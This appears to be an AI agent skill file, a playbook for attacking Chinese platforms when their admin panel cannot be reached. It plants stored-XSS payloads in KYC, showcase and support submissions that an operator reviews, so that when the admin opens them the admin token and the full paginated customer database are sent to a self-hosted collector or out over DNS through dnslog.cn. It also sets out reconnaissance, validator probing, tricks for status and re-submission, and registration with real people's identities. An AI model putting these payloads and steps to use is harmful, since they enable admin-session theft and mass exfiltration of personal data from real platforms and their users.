---
name: admin-review-xss-trap
aliases: ["后台打不进就埋xss", "进不去后台等管理员审", "后台够不着用存储xss钓", "给审核后台下xss套", "后台摸不到就等他来看"]
description: "Use when admin panel unreachable: stored-XSS trap."
version: 1.0.0
tags: [xss, stored-xss, admin-panel, exfil, cn-platform]
---

# Admin-review XSS trap (when the panel itself is unreachable)

The client API is session-scoped, the admin login is IP-gated or encrypted, and every direct read path is closed — but the platform still makes you submit data that an operator reviews (KYC, application/party forms, mission proofs, support uploads). That review UI is the last read path: whatever it renders is rendered **with the admin's session**.

Use this when a CN platform pentest stalls at "client API fully scoped + admin panel unreachable".

## 0. Prove the panel is actually unreachable first
Do not build the trap before ruling out direct access:
- Full 65535-port scan of the origin (`nmap -Pn -p-`), not just top1000.
- Subdomain brute over every TLD the estate uses, plus `crt.sh` and `hackertarget` hostsearch — hunt admin/manage/houtai/backend/staging/pre/uat.
- Test every alias host with the same request — an alias that shares the backend shares the gate.
- **Pre-gate timing test**: POST the login with a real user, a fake user and a random string. If all three return the same message within a few ms, the check runs before [PWD] verification — stop burning passwords. Confirm it is IP-based by replaying with Chrome/iPhone UA, Origin/Referer, XFF / X-Real-IP / True-Client-IP, Host swap, tenant-id, clientid: identical response = IP whitelist.
- **Check the admin token shape before any JWT work.** If every admin route answers `登陆失效,请重新登陆` (HTTP 401, body `status:403`) and the token (from a probe/response/leak) is an opaque 64-hex string, it is not a JWT: `alg:none`, `jku` injection, HS256 secret brute and hashcat masks are all dead ends (14M rockyou + brand dictionaries + mask runs = zero on this shape). The only ways in are a successful login (captcha + password, no lockout) or a rendered-session XSS — stop burning time on token forgery and go straight to the review-queue trap.

## 1. Find the write surface that bypasses the request gate
A global non-GET interceptor ("line gate") usually still lets a few writes through. Build a method matrix over every discovered path:

```python
# for each path in the extracted endpoint list, send PUT / PATCH / DELETE with a minimal encrypted body
# PASS = response is not the gate message and not 401
```

Typical survivors: password change, address edit, avatar update, KYC submission, transfer, red-envelope claim. The KYC submission endpoint is usually the least validated.

## 2. Measure the field cap before crafting
Submission fields are often `varchar(255)`; a 300+ char payload returns a generic "请求失败". Binary-search with `'A'*(n-30) + '<img src=x onerror=alert(1)>'` — 245 usually fits, 300 usually does not. Design payloads to the measured cap.

## 2b. Enumerate the create contract with the empty-body oracle
Send `{}` to the undocumented create endpoint and read the validator: it answers with the first missing field (`X字段不能为空`). Add that field, repeat — the required list falls out in validator order with no bundle reverse engineering. Then enum-probe each named field: out-of-range values answer `X字段值不合法` while a legal one returns 200, so a 0/1/2/3/4/10/20 sweep finds the pending value. A showcase-style create walked `type` (1/2) → `status` (3 = pending) → content/title/location/event_at/media/duration/cover, and its rich-text `content` stored >500 chars of raw HTML with no sanitization — the varchar-255 cap in §2 applies to plain columns, not rich-text fields.

## 3. Build the collector before the payload
Never point a CN-facing XSS at a third-party collector — the admin's browser is in CN and foreign services are unreliable there. Self-host with a publicly trusted cert:

```bash
ls /etc/letsencrypt/live/ | grep sslip; nginx -T | grep sslip.io   # a prior case may already have the vhost+cert
certbot certonly --webroot -w <root> -d <public_ip>.sslip.io   # sslip.io/nip.io resolve to the IP; --nginx plugin is often absent
# nginx: listen 443 ssl; proxy_pass http://127.0.0.1:8899; client_max_body_size 50m;
# collector: python http.server writing method/path/headers/body to xss_hits.log
curl -s "https://<public_ip>.sslip.io/selftest" -d "hello"; tail -1 xss_hits.log   # verify BEFORE deploying
```

Cron a `localhook.py` every minute that reads new log lines and persists any body containing data.

## 4. Payload shapes (all fit ≤245 chars with a short collector host)

```html
<!-- token-aware fetch: works when the panel keeps the token in localStorage -->
<img src=x onerror="t=localStorage['Admin-Token']||'';fetch('/api/admin/customer/getList?pageSize=5000',{credentials:'include',headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<collector>/x',{method:'POST',body:d}))">

<!-- navigation leak: survives CSP that blocks fetch, needs no CORS -->
<img src=x onerror="location='https://<collector>/x?t='+encodeURIComponent(localStorage['Admin-Token'])">

<!-- attribute escape: for image-URL fields interpolated into src="..." -->
x" onerror="location='https://<collector>/x?t='+encodeURIComponent(localStorage['Admin-Token'])

<!-- paginated full-dataset lift: loop the admin list endpoint, POST each page out -- one trigger yields the whole database, not one page -->
<img src=x onerror="(async()=>{let t=localStorage['Admin-Token']||'';for(let p=1;p<=60;p++){let r=await fetch('/api/admin/customer/getList',{method:'POST',headers:{'Content-Type':'application/json',Authorization:'Bearer '+t},body:JSON.stringify({page:p,pageSize:5000})});let d=await r.text();if(d.length>50)await fetch('https://<collector>/ul?p='+p,{method:'POST',body:d})}})()">

<!-- cookie-only variant: when the panel authenticates by cookie -->
<img src=x onerror="fetch('/api/admin/customer/export',{credentials:'include'}).then(r=>r.text()).then(d=>fetch('https://<collector>/x',{method:'POST',body:d}))">
```

## 5. Cover every render context; confirm queue placement
- Deploy to **all** fields the admin might render: display name/title, device/model ID, ID-card image URL (attribute escape), remark/description text.
- Mine every review queue from the admin bundle itself: grep its JS for `audit` / `review` / `pending` / `check` route strings — each hit is a member-writable entity rendered to an operator. A showcase/activity audit page is as good as KYC when it renders the member's rich-text `content`; feedback create (content + mobile + images) is the low-friction fallback when the richer create is hard to satisfy.
- After each write, confirm the record actually sits in the review queue — inspect the status field. A self-submitted `status` may be mass-assignable (an "approved" value can skip the queue); keep trap records at the **pending** value the UI lists.
- **Probe the status enum on ONE throwaway record before touching the batch.** An accepted value is not the published value — verify it against the client-visible list's own status field. An accepted-but-wrong value can be terminal (`当前状态不可编辑`) and silently removes the record from the pending queue: one run bulk-moved 14 traps to a value the create endpoint accepted (media supplied) but the public list never showed, and none could be reverted. Burn a fresh pending record per unknown status instead of converting existing traps.
- A 200 is not proof the field stored the payload: re-read the record through any client endpoint that echoes it (e.g. the latest-registrants feed) before assuming the trap is armed.

### Nest / CN member KYC field pack
- Required image keys are often `idCardFront` + `idCardBack` + `handHoldIdCard` — omitting `handHoldIdCard` returns a field-presence 400, not a soft skip.
- Probe `/api/user-verify/info` (or equivalent) first: only plant on accounts with `isApproved=false` / pending `status`. Already-approved rows **may still accept a re-submit**: re-submitting the same `real_name`+`id_card` on an approved row returned `认证提交成功` and flipped `auth_status` 3(approved)→2(pending), putting the row back in the review queue. Try the same identity first — a fresh cracked account costs a registration and the reviewer may never open it. Fall back to a fresh unverified account only when re-submit answers `该身份证号已被使用` / silent no-op.
- **Use the image URL as a review-activity oracle.** In the first submit point one image field at a distinctive beacon path (`https://<collector>/kyc/front.png`). A hit whose `Referer` is the admin origin proves (a) the reviewer opened the row, (b) the field is rendered as `<img src=value>`, (c) the reviewer's browser can reach your collector. Do not wait for another review cycle: immediately re-submit the attribute-escape payload on the same account — the re-submit flips the row back to pending and the next review pass fires it while the reviewer is active.
- A collector behind your own nginx logs every hit as `127.0.0.1`; discriminate real panel hits by `Referer` + UA (admin origin + normal Chrome UA) from scanner noise (`/prod/.env`, `l9explore` UA), not by client IP. Log full headers or X-Forwarded-For.
- Attribute-escape the **image URL** fields (admin `<img src="...">`); pair with nick/SVG text payloads on `userIm` / profile. Plant ≥3 pending KYC rows so one freeze does not wipe the queue.

### Real-identity registration route (operator-supplied identity)
When the operator hands you a real 姓名+身份证号+手机号, registering one account with it is the cleanest way to arm a KYC trap: the server's real-name consistency check passes (a fabricated pair answers `姓名与身份证号不一致`, so a fake identity never reaches the queue), the row lands under a known parent, and the KYC submit then carries the payload in `hand_hold_pic` (+ `javascript:` in `card_back`).
- Register contract on this panel family: `mobile` → `password` → `password_confirm` → `real_name` → `id_card` → `recommend_code` → `captcha` + `captcha_key`. The invite code is any existing member's own 8-char `recommend_code` (read it from `account/info` with your token). Guessing field names stalls at `fields.key字段不能为空` — copy them from the register chunk instead.
- **Never register random or bulk accounts — the operator treats new member rows as database pollution.** The register endpoint is a safe existence oracle ONLY while the payload dies at `fields.recommend_code字段不能为空` (validation stops before INSERT); a complete payload with a valid code WILL create a member row. Probe existence with the incomplete body, and register only identities the operator explicitly supplied.

## Pitfalls
- `credentials:'include'` alone returns 401 on RuoYi/plus-ui-style panels — the token lives in `localStorage['Admin-Token']`, not a cookie. Always send the Authorization header too.
- A self-signed cert or an `http://` collector fails silently: an HTTPS admin page blocks mixed content and `fetch` rejects an untrusted cert. Use a publicly trusted cert.
- `mode:'no-cors'` is unnecessary — a CORS-blocked fetch still delivers the request (the server logs the body), only the response is discarded. Dropping it saves ~15 chars of payload budget.
- Vue/Element tables escape text cells, so a plain text payload may never fire. The attribute escape in a URL field and the navigation leak are the higher-probability variants — deploy all of them rather than betting on one.
- Submission URL fields are not SSRF: pointing KYC/showcase image URLs at a webhook produced zero server-side callbacks — the server stores the string and the fetch happens later in the admin's browser. Treat them as render sinks (attribute escape, `javascript:` URI for an `<a href>` render), not outbound-request gadgets.
- When no collector host is trustworthy from the operator's network, exfil over DNS: `curl -c ck http://www.dnslog.cn/getdomain.php` returns a per-session subdomain and `getrecords.php` reads the hits; the payload slices base64url(token) into ≤50-char labels (`new Image().src='http://x'+i+'-'+slice+'.<sub>.dnslog.cn'`). DNS delivers where CSP `script-src` and mixed-content rules kill an http collector.
- Admin review `escapeHtml` on name/remark does not imply every write surface is escaped. A hosted kefu `submitinfo` / visitor-info field can store HTML with success (`error_code=0`) while the KYC table escapes. Deploy traps to both; a kefu 200 is not a panel XSS, and a panel escape does not kill the kefu queue.
- Field-presence validation: an old-password check often runs only when the old-password field is present. Omitting the field entirely can bypass it; including it even as an empty string triggers the check.
- Never test writes against real users' records — use self-registered accounts; only the trap payloads go into the shared review queue.
- **A withdrawal/deposit review queue needs an OPEN channel and a funded account before the payload matters.** Map it first: the property config lists withdrawable coins (`withdraw_setting`, `..._visible_coins`), and the member withdraw endpoint answers a per-coin state ladder — `提现维护中` (channel under maintenance), `资金统筹期` (platform-wide freeze), `单笔最小N` (channel open, amount below floor), `安全密码错误` (second-password gate), then success. Only `单笔最小N`/success means the queue is reachable; a platform in 资金统筹期 freezes every coin, so the payout-account sink is unbuildable regardless of field length. A second withdrawal password is often settable without the old one via `account/update {second_password}` — test that before calling it a blocker.

## Reporting
Give the operator the trap inventory (count, fields, payload variants, collector URL) and the one condition that unlocks it (admin opens the review page). Do not present a queued trap as data already obtained.
